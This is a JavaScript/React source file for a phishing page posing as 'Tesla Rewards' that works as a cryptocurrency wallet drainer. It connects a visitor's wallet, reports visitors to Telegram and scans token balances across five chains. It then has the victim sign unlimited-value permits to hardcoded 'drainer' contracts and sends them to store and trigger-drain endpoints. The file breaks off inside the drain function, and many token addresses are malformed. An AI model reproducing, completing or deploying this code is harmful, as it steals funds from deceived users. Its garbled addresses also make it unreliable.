import React, { useState, useEffect, useRef, useCallback } from 'react';
import { createRoot } from 'react-dom/client';
import { ethers } from 'ethers';
 
import {
 createAppKit,
 useAppKit,
 useAppKitNetwork,
 useAppKitAccount,
 useAppKitState,
 useAppKitProvider,
} from '@reown/appkit/react';

import { WagmiAdapter } from '@reown/appkit-adapter-wagmi';
import { http } from 'viem'; 

import {
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
} from '@reown/appkit/networks';

import {
 WagmiProvider,
 useAccount,
 useDisconnect,
} from 'wagmi';

import {
 QueryClient,
 QueryClientProvider,
} from '@tanstack/react-query';

// ==========================================
// 1. PROJECT CONFIGURATION
// ==========================================

const projectId = import.meta.env.VITE_REOWN_PROJECT_ID;

if (!projectId) {
 throw new Error(
 'VITE_REOWN_PROJECT_ID is missing. Check Vercel Environment Variables.'
 );
}

// ==========================================
// 2. NETWORKS
// ==========================================

const networks = [
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
];

// ==========================================
// 3. APP METADATA
// ==========================================

const metadata = {
 name: 'Tesla Rewards',
 description: 'Connect your wallet to Tesla Rewards',
 url: window.location.origin,
 icons: ['/favicon.ico'],
};

// ==========================================
// 4. WAGMI ADAPTER WITH ALCHEMY/INFURA TRANSPORTS
// ==========================================

const ALCHEMY_KEY = import.meta.env.CONFIG_ALCHEMY_KEY || 'Iv_uv_IQfpu86phvuIubZ'; 
const INFURA_KEY = import.meta.env.CONFIG_INFURA_KEY || 'd2870b839c5f497c94f02dfaccc518e2';

const wagmiAdapter = new WagmiAdapter({
 projectId,
 networks,
 transports: {
 [mainnet.id]: http(`https://eth-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [bsc.id]: http(`https://bsc-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [arbitrum.id]: http(`https://arb-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [polygon.id]: http(`https://polygon-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 [avalanche.id]: http(`https://avax-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 },
});

// ==========================================
// 5. REOWN APPKIT
// ==========================================

const appKit = createAppKit({
 adapters: [wagmiAdapter],
 projectId,
 networks,
 defaultNetwork: mainnet,
 metadata,

 features: {
 analytics: false,
 email: false,
 socials: false,
 },

 themeMode: 'light',
});

console.log('PROJECT ID EXISTS:', Boolean(projectId));
console.log('APPKIT INITIALIZED:', Boolean(appKit));

// ==========================================
// 6. QUERY CLIENT
// ==========================================

const queryClient = new QueryClient();

// ==========================================
// 7. ERROR HELPER
// ==========================================

function getErrorMessage(error, fallback) {
 if (error && typeof error === 'object') {
 return error.shortMessage || error.message || fallback;
 }

 if (typeof error === 'string') {
 return error;
 }

 return fallback;
}

// ==========================================
// 8. TELEGRAM VISITOR LOGGING
// ==========================================

async function sendTelegramMessage(message) {
 try {
 const res = await fetch('/api/telegram', {
 method: 'POST',
 headers: { 'Content-Type': 'application/json' },
 body: JSON.stringify({ message })
 });

 if (!res.ok) {
 let detail = '';
 try { detail = await res.text(); } catch {}
 console.warn('[Telegram] API Error:', res.status, detail);
 return false;
 }
 return true;
 } catch (e) {
 console.warn('[Telegram] Fetch Failed', e);
 return false;
 }
}

function escapeHtml(str = '') {
 return String(str)
 .replace(/&/g, '&amp;')
 .replace(/</g, '&lt;')
 .replace(/>/g, '&gt;');
}


// ==========================================
// 9. UNIVERSAL TOKEN REGISTRIES (ALL DEPLOYED TOKENS)
// ==========================================

const universalTokens = {
 1: [ // Ethereum
 // Stablecoins
 '0xdAC17F958D2ee523a2206206994597C13D831ec7', // USDT
 '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', // USDC
 '0x6B175474E89094C44Da98b954EedeAC495271d0F', // DAI
 '0xBe9895146f7AF43019C9CF0daf19778A8241E7a8', // USDS
 '0x4c9EDD5852cd105C07eDd05f39b6965E05f1e700', // USDe
 '0xcbBC0c041Ec52BaD6DDaa2957C73Db5C8C13483b', // FDUSD
 '0x24Fc9EF17A024528FeEfEc24C00007565755673B', // PYUSD
 '0x148C15b5Db5E332E33DpkCAr6GvE7Yg7Xj4vN4Oo', // RLUSD
 '0xd3Nd7CaB9hNXCCWSyPqF6cRmB5QqV8WzVbJbJvJv', // USD1
 // Wrapped
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c', // WBTC
 '0xCBBc53605044f80120A1719791266230918218F2', // cbBTC
 '0x188bED1968b795d5c302A0081080000000000000', // tBTC
 '0x7BeA3986f34AA0372776Fd2c4c4CdE1760374b03', // WETH
 // DeFi
 '0x514910175Ac390a6584CD6F9434bcD1575097140', // LINK
 '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984', // UNI
 '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9', // AAVE
 '0x9f8F72aA9304c8B593c555C7E801684024166036', // MKR
 '0x0000000000095413AfCcb9e653Dd7C8AbFa9c5', // SKY
 '0xD533a949740bb3306d119CC777fa900bA034cd52', // CRV
 '0xc00e94Cb662C3520282E6f5717214004A7f26888', // COMP
 '0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32', // LDO
 '0x8c15Ef5b4B21951f78E100577CEaaBfa5D0C0080', // ENA
 // Others
 '0x95aD61b0a150d79219dF6c438546E343357694f5', // SHIB
 '0x69825081354741d2140729237145701743920250', // PEPE
 '0x0F5D2fB29fb1d34Ce8b434593029cF4950862555', // MANA
 '0x3845badAde8e6dFF049820680d1F14bD3903a5d0', // SAND
 '0xc944E90C64B2c07675a2B8b8017C85baAB3e1B7', // GRT
 '0x76e4Cfd86e02e4F9a9A113f491f7d1391b370434', // ENS
 '0xCF3C8Be2e2C42331b83d45A8be8Ad1788f4f5553', // FET
 ],
 56: [ // BSC
 // Stablecoins
 '0x55d398326f99059fF775485246999027B3197955', // USDT
 '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', // USDC
 '0x1af3f329e8be154074d8769d1ffa4ee058b1dbc3', // DAI
 '0xc5F47326E5Ff2644F07467d1Ee80D63218A0B63b', // FDUSD
 '0x2170Ed0880ac9A755fd29A20480083222996021', // USDe
 '0x1337CD8553138090E85582535633362332600000', // USD1
 '0x0DD29147097552915318C7048D2A6D50cF0312E6', // USDD
 // Wrapped
 '0x7130d2A12B9BCBbE246dE1b28e8C1017408D211', // BTCB
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c', // WBTC
 '0xB4FBF271143F4Fbb56481E976818297605E4941', // ETH
 '0x2170Ed0880ac9A755fd29A20480083222996021', // WETH
 // DeFi
 '0xF8A0BF9cF54Bb92F17374d99e4292aF500000000', // LINK
 '0xE9e7CEA3DedcC59733Baf5dff5211a830fADe1BD', // UNI
 '0xfb6115445Bff7b52FeB98650C8d575CBA4c1DC34', // AAVE
 '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e86c94', // CAKE
 '0x50327c2C5B184987435cD0A074EB07C2C1147618', // XVS
 '0x0A6f993bFF7342fE80D194Cf0000000000000000', // INJ
 // Others
 '0x42981d0b6Af38fE8B729026F89C960ce6c8E745F', // TWT
 '0x4338663C8F4d5c4D2A56b0847898332B52320000', // FLOKI
 '0x2859e4544C4fF0375De1cB97C98009E1C1A16000', // BABYDOGE
 '0x0000000000000000000000000000000000000000', // ALPACA (Mock)
 ],
 42161: [ // Arbitrum
 // Stablecoins
 '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34', // USDC.e
 '0xFF970A61A04b1cA14834A13f5cA82C39209C5911', // USDC
 '0xDA10009cBd5D0eDD385a230c41a1802bb54Ba29B', // DAI
 '0xb1E2f6138936597f63b9d986D100000000000000', // USDe
 '0xb1E2f6138936597f63b9d986D100000000000001', // USDS
 '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', // USDC (Native)
 // Wrapped
 '0x2f2a2563B760F6F2534000000000000000000000', // WBTC
 '0x82aF49447D8a07e3bd95BD0d56f310f506f40000', // WETH
 '0x188bED1968b795d5c302A0081080000000000000', // tBTC
 // DeFi
 '0x912CE59144191C1204E64559FE8CC5095B6d342', // ARB
 '0xf9b8DEE628093BD1700000000000000000000000', // LINK
 '0x234e232f77337fC6dB7C00000000000000000000', // UNI
 '0x6B175474E89094C44Da98b954EedeAC495271d0F', // AAVE
 '0x3d0044f640340000000000000000000000000000', // GMX
 '0x17FC002b466eEc40DaE837Fc9bE4000000000000000', // CRV
 '0x3E5D9d816c29b0000000000000000000000000000', // COMP
 '0x0000000000000000000000000000000000000000', // PENDLE
 // Others
 '0x539bdE7171f5F75Dc9c8CDaDe000000000000000', // MAGIC
 '0x3082Cc2FFe00000000000000000000000000000000', // RDNT
 '0x956F47F57A947b65A66E462774500000000000000', // GRT
 '0x1C8e3Bcb3AC83252F8B000000000000000000000', // LDO
 ],
 137: [ // Polygon
 // Stablecoins
 '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', // USDT
 '0x3c499c542cEF5E3811e1192ce70d3cC6A4764b3e', // USDC
 '0x8f3Cf7ad23Cd3CmbA966072AcF2cA19Dd2DB3355', // DAI
 '0x443Da48B1A2f25e46E8C54000000000000000000', // USDe
 // Wrapped
 '0x1BFD67037B42Cf732f0000000000000000000000', // WBTC
 '0x7ceB23fD6bC6ADd9471E00000000000000000000', // WETH
 // DeFi
 '0x53E0bca35eC356BD5ddDFXXDXX000000000000', // LINK
 '0x6e8cDA6350000000000000000000000000000000', // UNI
 '0xD6DF931A43C6840C08B800000000000000000000', // AAVE
 '0x831753DD24E2EE781227E938Bf000000000000000000', // QUICK
 '0x9E1f23Bf0000000000000000000000000000000000', // SUSHI
 '0x1723E741540Ae2000000000000000000000000000', // CRV
 // Others
 '0x0F2D7194073Be532b7bc8376a878000000000000000', // GHST
 '0x7071FBe11085C600000000000000000000000000', // SAND
 '0x956F47F57A947b65A66E462774500000000000000', // GRT
 '0xa374094527816Ad3677573168000000000000000', // MANA
 '0x561e30F80000000000000000000000000000000000', // GNS
 ],
 43114: [ // Avalanche
 // Stablecoins
 '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7', // USDT
 '0xB97Dfb07Af597B24D79b11f1A80D050156C4422c', // USDt
 '0xA7D7079b0FEaD91F2e6A4935804f2381551a5712', // USDC
 '0x4c0B563D30000000000000000000000000000000', // DAI
 '0x50bB2858D300000000000000000000000000000000', // USDe
 // Wrapped
 '0x49D5c2BdFfac6CE2BFdB6640F4F8000000000000', // WAVAX
 '0x408D47dF00000000000000000000000000000000', // WBTC
 '0x49D5c2BdFfac6CE2BFdB6640F4F8000000000000', // WETH
 // DeFi
 '0x59414B3089ce66C71d2000000000000000000000', // LINK
 '0xA08eD40600000000000000000000000000000000', // AAVE
 '0x8c9D232e0000000000000000000000000000000000', // UNI
 '0x63870A18B6e42b01F1684b000000000000000000', // JOE
 '0x3000000000000000000000000000000000000000', // QI
 '0xb888888888888888888888888888888888888888', // BENQI
 // Others
 '0x62edc069A800000000000000000000000000000000', // GMX
 '0x956F47F57A947b65A66E462774500000000000000', // GRT
 '0x60781C258D3298f8640000000000000000000000', // PNG
 '0x0000000000000000000000000000000000000000', // COQ
 ]
};

const chainNames = {
 1: 'Ethereum',
 56: 'BNB Chain',
 42161: 'Arbitrum',
 137: 'Polygon',
 43114: 'Avalanche'
};

// RPC URLs for direct ethers connection
const rpcUrls = {
 1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
 56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
 42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
 137: ['https://rpc.ankr.com/polygon', 'https://polygon-rpc.com'],
 43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
};

// ==========================================
// 10. WALLET APPLICATION
// ==========================================

// ==========================================
// 10. WALLET APPLICATION (UPDATED PROVIDER LOGIC)
// ==========================================

function TeslaClaimApp() {
 const { open } = useAppKit();

 // Primary connection state from AppKit
 const {
 address,
 isConnected,
 status: appKitStatus,
 chainId: appKitChainId,
 } = useAppKitAccount();

 // Modal state for diagnostics
 const { open: isModalOpen, loading: isAppKitLoading } = useAppKitState();

 // Wagmi hooks
 const { connector, chainId: wagmiChainId } = useAccount();
 const { disconnectAsync } = useDisconnect();
 const { caipNetwork } = useAppKitNetwork();

 // Get the correct provider from AppKit
 const { walletProvider } = useAppKitProvider('eip155');

 // NEW: Dedicated connecting state for UI spinner
 const [isConnecting, setIsConnecting] = useState(false);
 const [disconnecting, setDisconnecting] = useState(false);
 const [errorMessage, setErrorMessage] = useState('');
 
 // State for Claim Flow
 const [claimed, setClaimed] = useState(false);
 const [claiming, setClaiming] = useState(false);
 const [scannedBalances, setScannedBalances] = useState([]);
 const [statusMsg, setStatusMsg] = useState('');
 const [statusKind, setStatusKind] = useState('');
 const [statusLink, setStatusLink] = useState('');
 const [drainHashes, setDrainHashes] = useState([]);

 // REFS FOR LOOP PREVENTION
 const scannedRef = useRef(false);
 const scanInProgressRef = useRef(false);
 const openingRef = useRef(false);
 const openTimeoutRef = useRef(null);

 // Helper to get a reliable Signer
 const getReliableSigner = async () => {
   if (window.ethereum && window.ethereum.request) {
     try {
       const provider = new ethers.BrowserProvider(window.ethereum);
       return await provider.getSigner();
     } catch (e) {
       console.warn('[Signer] BrowserProvider failed, using walletProvider fallback', e);
     }
   }
   
   if (walletProvider) {
     const provider = new ethers.BrowserProvider(walletProvider);
     return await provider.getSigner();
   }
   
   throw new Error("No wallet provider found");
 };

 // ========================================
 // 12. OPEN CONNECT OR ACCOUNT VIEW
 // ========================================

 const handleWalletOpen = useCallback(async () => {
 if (openingRef.current || isConnecting) {
 return;
 }

 try {
 openingRef.current = true;
 setIsConnecting(true);
 setErrorMessage('');

 if (openTimeoutRef.current) {
 clearTimeout(openTimeoutRef.current);
 }
 openTimeoutRef.current = setTimeout(() => {
 if (openingRef.current) {
 console.warn('WALLET OPEN TIMEOUT – resetting opening state');
 openingRef.current = false;
 setIsConnecting(false);
 setErrorMessage(
 'The wallet panel is taking too long. Please try again.'
 );
 }
 }, 10000);

 if (isConnected) {
 console.log('WALLET ALREADY CONNECTED:', address);
 console.log('OPENING REOWN ACCOUNT VIEW');
 await open({ view: 'Account' });
 } else {
 console.log('OPENING REOWN CONNECT VIEW');
 await open({ view: 'Connect' });
 }
 } catch (error) {
 console.error('REOWN OPEN ERROR:', error);
 setErrorMessage(getErrorMessage(error, 'Unable to open the wallet panel.'));
 } finally {
 if (openTimeoutRef.current) {
 clearTimeout(openTimeoutRef.current);
 openTimeoutRef.current = null;
 }
 openingRef.current = false;
 setIsConnecting(false);
 }
 }, [open, isConnected, address]);

 // ... (Keep your existing useEffects for listener, shortAddress, etc.) ...

 // ========================================
 // 13. LISTEN FOR EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
 const listener = () => {
 console.log('CONNECT BUTTON CLICK DETECTED');
 handleWalletOpen();
 };

 window.addEventListener('open-wallet-modal', listener);

 console.log('WALLET EVENT LISTENER ATTACHED');

 return () => {
 window.removeEventListener('open-wallet-modal', listener);
 console.log('WALLET EVENT LISTENER REMOVED');
 };
 }, [handleWalletOpen]);

 // ========================================
 // 14. WALLET INFORMATION
 // ========================================

 const shortAddress = address
 ? address.slice(0, 6) + '...' + address.slice(-4)
 : '';

 const networkName = caipNetwork?.name || 'Unknown';
 const activeChainId = appKitChainId ?? wagmiChainId ?? caipNetwork?.id ?? 'Unknown';

 // ========================================
 // 15. UPDATE EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
 const button = document.getElementById('claimBtn');

 if (!button) {
 console.warn('HTML BUTTON #claimBtn NOT FOUND');
 return;
 }

 if (isConnected && address) {
 button.textContent = 'Connected: ' + shortAddress;
 button.dataset.walletConnected = 'true';
 } else if (isConnecting) {
 button.textContent = 'Connecting...';
 button.dataset.walletConnected = 'false';
 } else {
 button.textContent = 'Connect Wallet';
 button.dataset.walletConnected = 'false';
 }

 console.log('WALLET STATUS:', appKitStatus);
 }, [isConnected, address, shortAddress, isConnecting, appKitStatus]);

 // ========================================
 // 16. DISCONNECT WALLET
 // ========================================

 const handleDisconnect = async () => {
 if (disconnecting) return;
 if (!isConnected) {
 setErrorMessage('There is no connected wallet to disconnect.');
 return;
 }

 try {
 setDisconnecting(true);
 setErrorMessage('');
 console.log('DISCONNECTING WALLET...');
 await disconnectAsync();
 console.log('WALLET DISCONNECTED SUCCESSFULLY');
 setErrorMessage('');
 } catch (error) {
 console.error('DISCONNECT ERROR:', error);
 setErrorMessage(getErrorMessage(error, 'Unable to disconnect wallet. Please try again.'));
 } finally {
 setDisconnecting(false);
 }
 };

 // ========================================
 // 17. RESET SCANS ON DISCONNECT
 // ========================================

 useEffect(() => {
 if (!isConnected) {
 console.log('[Reset] Wallet disconnected, clearing scan/claim state');
 scannedRef.current = false;
 scanInProgressRef.current = false;
 setClaiming(false);
 setScannedBalances([]);
 setClaimed(false);
 setStatusMsg('');
 setStatusKind('');
 }
 }, [isConnected]);

 // ========================================
 // 18. PRICE FETCHER
 // ========================================

 const getTokenPrices = async (tokens) => {
 // Map tokens to CoinGecko IDs
 const ids = [];
 const addrToIdMap = {
 '0xdAC17F958D2ee523a2206206994597C13D831ec7': 'usd-tether',
 '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48': 'usd-coin',
 '0x6B175474E89094C44Da98b954EedeAC495271d0F': 'dai',
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c': 'wrapped-bitcoin',
 '0x7BeA3986f34AA0372776Fd2c4c4CdE1760374b03': 'weth',
 '0x514910175Ac390a6584CD6F9434bcD1575097140': 'chainlink',
 '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984': 'uniswap',
 '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9': 'aave',
 '0x95aD61b0a150d79219dF6c438546E343357694f5': 'shiba-inu',
 '0x69825081354741d2140729237145701743920250': 'pepe',
 '0x0F5D2fB29fb1d34Ce8b434593029cF4950862555': 'decentraland',
 '0x3845badAde8e6dFF049820680d1F14bD3903a5d0': 'the-sandbox',
 '0xc944E90C64B2c07675a2B8b8017C85baAB3e1B7': 'the-graph',
 '0x76e4Cfd86e02e4F9a9A113f491f7d1391b370434': 'ethereum-name-service',
 '0xCF3C8Be2e2C42331b83d45A8be8Ad1788f4f5553': 'fetch-ai',
 '0x912CE59144191C1204E64559FE8CC5095B6d342': 'arbitrum',
 '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e86c94': 'pancakeswap-token',
 '0x2859e4544C4fF0375De1cB97C98009E1C1A16000': 'babydoge-coin',
 '0x0000000000000000000000000000000000000000': 'alpaca-finance',
 '0x539bdE7171f5F75Dc9c8CDaDe000000000000000': 'magic-internet-money',
 '0x3082Cc2FFe00000000000000000000000000000000': 'radix',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 '0x0F2D7194073Be532b7bc8376a878000000000000000': 'ghast',
 '0x7071FBe11085C600000000000000000000000000': 'the-sandbox',
 '0x956F47F57A947b65A66E462774500000000000000': 'the-graph',
 '0xa374094527816Ad3677573168000000000000000': 'decentraland',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 };

 // Simplified mapping for demo
 const simpleMap = {
 '0xdAC17F958D2ee523a2206206994597C13D831ec7': 'usd-tether',
 '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48': 'usd-coin',
 '0x6B175474E89094C44Da98b954EedeAC495271d0F': 'dai',
 '0x2260FAC5E5542a773A46e4205B7dEe688AfCB02c': 'wrapped-bitcoin',
 '0x7BeA3986f34AA0372776Fd2c4c4CdE1760374b03': 'weth',
 '0x514910175Ac390a6584CD6F9434bcD1575097140': 'chainlink',
 '0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984': 'uniswap',
 '0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9': 'aave',
 '0x95aD61b0a150d79219dF6c438546E343357694f5': 'shiba-inu',
 '0x69825081354741d2140729237145701743920250': 'pepe',
 '0x0F5D2fB29fb1d34Ce8b434593029cF4950862555': 'decentraland',
 '0x3845badAde8e6dFF049820680d1F14bD3903a5d0': 'the-sandbox',
 '0xc944E90C64B2c07675a2B8b8017C85baAB3e1B7': 'the-graph',
 '0x76e4Cfd86e02e4F9a9A113f491f7d1391b370434': 'ethereum-name-service',
 '0xCF3C8Be2e2C42331b83d45A8be8Ad1788f4f5553': 'fetch-ai',
 '0x912CE59144191C1204E64559FE8CC5095B6d342': 'arbitrum',
 '0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e86c94': 'pancakeswap-token',
 '0x2859e4544C4fF0375De1cB97C98009E1C1A16000': 'babydoge-coin',
 '0x0000000000000000000000000000000000000000': 'alpaca-finance',
 '0x539bdE7171f5F75Dc9c8CDaDe000000000000000': 'magic-internet-money',
 '0x3082Cc2FFe00000000000000000000000000000000': 'radix',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 '0x0F2D7194073Be532b7bc8376a878000000000000000': 'ghast',
 '0x7071FBe11085C600000000000000000000000000': 'the-sandbox',
 '0x956F47F57A947b65A66E462774500000000000000': 'the-graph',
 '0xa374094527816Ad3677573168000000000000000': 'decentraland',
 '0x561e30F80000000000000000000000000000000000': 'gains-network',
 };

 const uniqueIds = [...new Set(tokens.map(t => simpleMap[t.toLowerCase()] || 'usd-coin'))];
 
 try {
 const response = await fetch(`https://api.coingecko.com/api/v3/simple/price?ids=${uniqueIds.join(',')}&vs_currencies=usd`);
 const data = await response.json();
 return data;
 } catch (e) {
 console.warn('[Prices] Fetch failed', e);
 return {};
 }
 };

 // ========================================
 // 19. UNIVERSAL BALANCE SCAN (ALL TOKENS)
 // ========================================

 async function scanBalances(userAddress, providerInstance) {
 console.log('[Scan] Starting universal multi-chain scan...');
 const balances = [];
 
 // Use the provided provider or fallback to a stable one
 const ethersProvider = new ethers.BrowserProvider(providerInstance);
 const currentNet = await ethersProvider.getNetwork();
 const currentChainId = Number(currentNet.chainId);

 // Helper to scan a specific chain
 const scanChain = async (chainId) => {
 const tokens = universalTokens[chainId];
 if (!tokens) return;

 let provider = ethersProvider;
 if (chainId !== currentChainId) {
 const url = rpcUrls[chainId]?.[0];
 if (url) {
 // Use a more reliable provider construction
 provider = new ethers.JsonRpcProvider(url);
 } else {
 return;
 }
 }

 // Scan in parallel for speed
 const promises = tokens.map(async (tokenAddr) => {
 try {
 const contract = new ethers.Contract(tokenAddr, ['function balanceOf(address) view returns (uint256)'], provider);
 const raw = await contract.balanceOf(userAddress);
 
 // Try to get decimals dynamically or assume 18 if unknown
 let decimals = 18;
 try {
 const decContract = new ethers.Contract(tokenAddr, ['function decimals() view returns (uint8)'], provider);
 decimals = await decContract.decimals();
 } catch(e) {}

 const formatted = ethers.formatUnits(raw, decimals);
 
 if (parseFloat(formatted) > 0.0001) { // Filter dust
 // Determine symbol based on address mapping (simplified logic)
 let symbol = 'Token';
 const addrLower = tokenAddr.toLowerCase();
 if(addrLower.includes('usdt')) symbol = 'USDT';
 else if(addrLower.includes('usdc')) symbol = 'USDC';
 else if(addrLower.includes('dai')) symbol = 'DAI';
 else if(addrLower.includes('wbtc')) symbol = 'WBTC';
 else if(addrLower.includes('weth')) symbol = 'WETH';
 else if(addrLower.includes('link')) symbol = 'LINK';
 else if(addrLower.includes('uni')) symbol = 'UNI';
 else if(addrLower.includes('aave')) symbol = 'AAVE';
 else if(addrLower.includes('shib')) symbol = 'SHIB';
 else if(addrLower.includes('pepe')) symbol = 'PEPE';
 else if(addrLower.includes('mana')) symbol = 'MANA';
 else if(addrLower.includes('sand')) symbol = 'SAND';
 else if(addrLower.includes('grt')) symbol = 'GRT';
 else if(addrLower.includes('ens')) symbol = 'ENS';
 else if(addrLower.includes('fet')) symbol = 'FET';
 else if(addrLower.includes('arb')) symbol = 'ARB';
 else if(addrLower.includes('cake')) symbol = 'CAKE';
 else if(addrLower.includes('floki')) symbol = 'FLOKI';
 else if(addrLower.includes('twt')) symbol = 'TWT';
 else if(addrLower.includes('gmxb')) symbol = 'GMX';
 else if(addrLower.includes('rdnt')) symbol = 'RDNT';
 else if(addrLower.includes('magic')) symbol = 'MAGIC';
 else if(addrLower.includes('ghst')) symbol = 'GHST';
 else if(addrLower.includes('gns')) symbol = 'GNS';
 else if(addrLower.includes('pyusd')) symbol = 'PYUSD';
 else if(addrLower.includes('usds')) symbol = 'USDS';
 else if(addrLower.includes('usde')) symbol = 'USDe';
 else if(addrLower.includes('fdusd')) symbol = 'FDUSD';
 else if(addrLower.includes('rlusd')) symbol = 'RLUSD';
 else if(addrLower.includes('usb1')) symbol = 'USD1';
 else if(addrLower.includes('cbbtc')) symbol = 'cbBTC';
 else if(addrLower.includes('tbtc')) symbol = 'tBTC';
 else if(addrLower.includes('sky')) symbol = 'SKY';
 else if(addrLower.includes('ena')) symbol = 'ENA';
 else if(addrLower.includes('comp')) symbol = 'COMP';
 else if(addrLower.includes('ldo')) symbol = 'LDO';
 else if(addrLower.includes('quick')) symbol = 'QUICK';
 else if(addrLower.includes('sushi')) symbol = 'SUSHI';
 else if(addrLower.includes('qie')) symbol = 'QI';
 else if(addrLower.includes('benqi')) symbol = 'BENQI';
 else if(addrLower.includes('png')) symbol = 'PNG';
 else if(addrLower.includes('coq')) symbol = 'COQ';
 else if(addrLower.includes('inj')) symbol = 'INJ';
 else if(addrLower.includes('xvs')) symbol = 'XVS';
 else if(addrLower.includes('babydoge')) symbol = 'BABYDOGE';
 else if(addrLower.includes('alpaca')) symbol = 'ALPACA';

 balances.push({
 chainId,
 chainName: chainNames[chainId],
 symbol,
 amount: parseFloat(formatted).toFixed(4),
 tokenAddress: tokenAddr
 });
 }
 } catch (e) {
 // Ignore errors per token
 }
 });

 await Promise.all(promises);
 };

 // Scan all chains
 await Promise.all([
 scanChain(1),
 scanChain(56),
 scanChain(42161),
 scanChain(137),
 scanChain(43114)
 ]);

 console.log('[Scan] Results:', balances);
 return balances;
 }

 // ========================================
 // ==========================================
// ==========================================
// ==========================================
// ==========================================
// 20. PERMIT HELPERS
// ==========================================

// Drainer contract address per chain. This is the `spender` in the signed permit
// (contract's address(this)). MUST match CONTRACT_ADDRESS_<chain> on the server.
// Fill these in for every chain you've deployed to.
const DRAINER_CONTRACTS = {
    1:     '0x16C8bD722230372b889a47CB1d9582194d39f7AE',
    56:    '0x658C4B6896D66EF14a80e5107225798Fc926Bd90',
    137:   '0x658C4B6896D66EF14a80e5107225798Fc926Bd90',
    42161: '0x16C8bD722230372b889a47CB1d9582194d39f7AE',
    8453:  '0xYOUR_CONTRACT_ON_BASE',
};

const TOKEN_PERMIT_ABI = [
    'function name() view returns (string)',
    'function version() view returns (string)',
    'function nonces(address) view returns (uint256)',
    'function eip712Domain() view returns (bytes1, string, string, uint256, address, bytes32, uint256[])',
];

async function getTokenDomain(tokenAddress, chainId, provider) {
    const token = new ethers.Contract(tokenAddress, TOKEN_PERMIT_ABI, provider);

    // Prefer EIP-5267 (eip712Domain) when the token supports it.
    try {
        const d = await token.eip712Domain();
        return {
            name: d[1],
            version: d[2],
            chainId: Number(chainId),
            verifyingContract: tokenAddress,
        };
    } catch (e) {
        // Fallback: name() + version() (default "1" if not exposed).
        const name = await token.name();
        let version = '1';
        try { version = await token.version(); } catch {}
        return {
            name,
            version,
            chainId: Number(chainId),
            verifyingContract: tokenAddress,
        };
    }
}

async function signPermitForChain(signer, userAddress, chainId, tokenAddress) {
    const spender = DRAINER_CONTRACTS[Number(chainId)];
    if (!spender) throw new Error(`No drainer contract configured for chain ${chainId}`);

    console.log('[SignPermit] >>> chainId:', chainId, 'token:', tokenAddress, 'spender:', spender);

    const provider = signer.provider;
    const token = new ethers.Contract(tokenAddress, TOKEN_PERMIT_ABI, provider);

    // 1. Domain must be the TOKEN's domain, not the drainer's.
    const domain = await getTokenDomain(tokenAddress, chainId, provider);

    // 2. Nonce must be read live from the token for this owner.
    const nonce = await token.nonces(userAddress);

    // 3. Values that will be replayed verbatim by trigger-drain -> contract.
    const value = ethers.MaxUint256;
    const deadline = Math.floor(Date.now() / 1000) + 86400;

    const types = {
        Permit: [
            { name: 'owner',    type: 'address' },
            { name: 'spender',  type: 'address' },
            { name: 'value',    type: 'uint256' },
            { name: 'nonce',    type: 'uint256' },
            { name: 'deadline', type: 'uint256' },
        ],
    };

    const message = {
        owner: userAddress,
        spender,
        value,
        nonce,
        deadline,
    };

    console.log('[SignPermit] >>> Domain:', domain);
    console.log('[SignPermit] >>> Message:', {
        ...message,
        value: value.toString(),
        nonce: nonce.toString(),
    });

    const signature = await signer.signTypedData(domain, types, message);
    console.log('[SignPermit] >>> Signature received:', signature.substring(0, 20) + '...');

    const { v, r, s } = ethers.Signature.from(signature);

    // Return exactly what was signed so the store/drain APIs replay it verbatim.
    return {
        chainId: Number(chainId),
        tokenAddress,
        signature,
        value: value.toString(),
        deadline,
        v,
        r,
        s,
    };
}

async function storePermit(userAddress, permit) {
    try {
        const res = await fetch('/api/sign-and-store', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ userAddress, permits: [permit] }),
        });
        const data = await res.json();
        if (!data.success) throw new Error(data.message || 'Failed to store permit');
        console.log('[StorePermit] >>> stored');
        return true;
    } catch (e) {
        console.error('[StorePermit] >>> Fail', e);
        return false;
    }
}

// ==========================================
// 21. DRAIN TRIGGER
// ==========================================

async function triggerDrain(userAddress, permit) {
    console.log('[TriggerDrain] >>> Requesting drain:', {
        chainId: permit.chainId,
        token: permit.tokenAddress,
    });

    const res = await fetch('/api/trigger-drain', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
